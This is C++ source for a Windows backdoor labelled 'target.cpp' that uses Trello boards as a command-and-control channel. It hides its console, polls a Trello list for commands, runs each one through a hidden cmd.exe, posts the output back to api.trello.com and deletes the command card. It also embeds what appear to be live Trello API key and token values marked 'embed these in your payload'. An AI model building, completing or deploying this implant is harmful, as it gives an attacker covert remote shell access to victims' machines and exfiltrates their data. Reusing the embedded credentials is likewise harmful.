// target.cpp
// Compile: cl /EHsc target.cpp /link winhttp.lib
#include "http_utils.h"
#include <cstdio>
#include <thread>
#include <chrono>
#include <iostream>
// cmd.exe writes to standard output and standard error into the pipe, and the parent process reads those bytes directly using ReadFile(). This is how ExecCommand() captures the output as a std::string that can later be sent back through the Trello API.

// --- Configuration (embed these in your payload) ---
const std::string API_KEY  = "a2375382ce03d69998c5f008cea2d7fa";
const std::string TOKEN    = "ATTA2fca34e54d2c1c8c415d35b806fd182c0ac1f2b5f92e555c4f0c53b3df5c75e4B1BBAEDA";
const std::string BOARD_ID = "sIW51uJ8";
const std::string COMMANDS_LIST_ID = "6a6ca4a36f0fdda9c3e26595";
const std::string RESULTS_LIST_ID  = "6a6cb0d238443b157e6481cc";

std::wstring BuildPath(const std::string& endpoint) {
    std::string full = endpoint;
    if (full.find('?') != std::string::npos)
        full += "&key=" + API_KEY + "&token=" + TOKEN;
    else
        full += "?key=" + API_KEY + "&token=" + TOKEN;
    return std::wstring(full.begin(), full.end());
}

// Execute a command and capture its output.
std::string ExecCommand(const std::string& cmd) {
    std::string output;
    // hRead and hWrite are the read and write ends of the pipe.
    HANDLE hRead, hWrite;
    // TRUE field indicates child processes may inherit these handles.
    SECURITY_ATTRIBUTES sa = { sizeof(sa), NULL, TRUE };
    if (!CreatePipe(&hRead, &hWrite, &sa, 0)) return "CreatePipe failed";

    // Set up STARTUPINFO to redirect stdout and stderr to the pipe.
    STARTUPINFO si = { sizeof(si) };
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    si.hStdOutput = hWrite;
    si.hStdError  = hWrite;

    // Create the child process to run the command.
    PROCESS_INFORMATION pi = {0};
    // cmd.exe /c <cmd>
    // /c switch means: Execute the command and then terminate.
    std::string cmdLine = "cmd.exe /c " + cmd;
    std::vector<char> cmdLineBuf(cmdLine.begin(), cmdLine.end());
    cmdLineBuf.push_back('\0');

    // Execute the command
    if (CreateProcess(NULL, cmdLineBuf.data(), NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi)) {
        // Close the write end of the pipe in the parent process, so we can read from the read end.
        CloseHandle(hWrite);
        char buf[4096];
        DWORD read;
        // Read the output of the command from the pipe.
        while (ReadFile(hRead, buf, sizeof(buf), &read, NULL) && read > 0)
            output.append(buf, read);
        CloseHandle(hRead);
        WaitForSingleObject(pi.hProcess, INFINITE);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    } else {
        CloseHandle(hWrite);
        CloseHandle(hRead);
        return "Failed to execute command";
    }
    return output;
}

// Simple JSON string escape
std::string JsonEscape(const std::string& s) {
    std::string out;
    out.reserve(s.size() + 10);
    for (char c : s) {
        switch (c) {
            case '"':  out += "\\\""; break;
            case '\\': out += "\\\\"; break;
            case '\b': out += "\\b";  break;
            case '\f': out += "\\f";  break;
            case '\n': out += "\\n";  break;
            case '\r': out += "\\r";  break;
            case '\t': out += "\\t";  break;
            default:
                if ((unsigned char)c < 0x20) {
                    // other control chars: encode as \u00XX
                    char buf[8];
                    snprintf(buf, sizeof(buf), "\\u%04x", (unsigned char)c);
                    out += buf;
                } else {
                    out += c;
                }
        }
    }
    return out;
}

void PostResults(const std::string& command, const std::string& result) {
    // 1. Build JSON body
    std::string jsonBody =
        "{\"idList\":\"" + JsonEscape(RESULTS_LIST_ID) +
        "\",\"name\":\"" + JsonEscape(command.substr(0, 50)) +   // limit name length
        "\",\"desc\":\"" + JsonEscape(result) + "\"}";

    // 2. URL only contains auth
    std::string urlPath = "/1/cards?key=" + API_KEY + "&token=" + TOKEN;
    std::wstring wUrlPath(urlPath.begin(), urlPath.end());

    // 3. POST with JSON body
    std::string response = HttpPost(L"api.trello.com", wUrlPath.c_str(), jsonBody);

    // Optional: check response for errors (debug)
    // printf("PostResults response: %s\n", response.c_str());
}

void DeleteCommandCard(const std::string& cardId) {
    std::string deletePath = "/1/cards/" + cardId;
    std::wstring wDeletePath = BuildPath(deletePath);
    HttpDelete(L"api.trello.com", wDeletePath.c_str());
}

int main() {
    // Hide console window (optional)
    ShowWindow(GetConsoleWindow(), SW_HIDE);

    while (true) {
        // 1. Fetch open cards from Commands list
        std::cout << "Fetching commands from Trello...\n";
        std::string listPath = "/1/lists/" + COMMANDS_LIST_ID + "/cards?filter=open";

        std::cout << "List path: " << listPath << "\n";

        std::wstring wListPath = BuildPath(listPath);
        std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());
        std::cout << "Cards JSON: " << cardsJson << "\n";
        if (cardsJson.empty()) {
            std::this_thread::sleep_for(std::chrono::seconds(5));
            continue;
        }

        // Extract card IDs and names (commands)
        std::vector<std::string> cardIds   = JsonExtractArrayStrings(cardsJson, "id");

        std::cout << "Card IDs: ";
        for (const auto& id : cardIds) std::cout << id << " ";
        std::cout << "\n";

        std::vector<std::string> cardNames = JsonExtractArrayStrings(cardsJson, "name");

        std::cout << "Card Names: ";
        for (const auto& name : cardNames) std::cout << name << " ";
        std::cout << "\n";

        std::vector<std::string> cardDescs = JsonExtractArrayStrings(cardsJson, "desc");
        std::cout << "Card Descriptions: ";
        for (const auto& desc : cardDescs) std::cout << desc << " ";
        std::cout << "\n";

        if (!cardIds.empty()) {
            // Process the first card only (oldest? depends on Trello order; we can sort by position later)
            std::string cmdId   = cardIds[0];
            std::string command = cardNames[0];

            // 2. Execute the command

            std::cout << "Executing command: " << command << "\n";
            std::string result = ExecCommand(command);

            // 3. Post result to Results list
            std::cout << "Posting results back to Trello...\n";
            PostResults(command, result);

            // 4. Delete the command card
            std::cout << "Deleting command card: " << cmdId << "\n";
            DeleteCommandCard(cmdId);
        }

        // Wait before next poll
        std::this_thread::sleep_for(std::chrono::seconds(5));
    }
    return 0;
}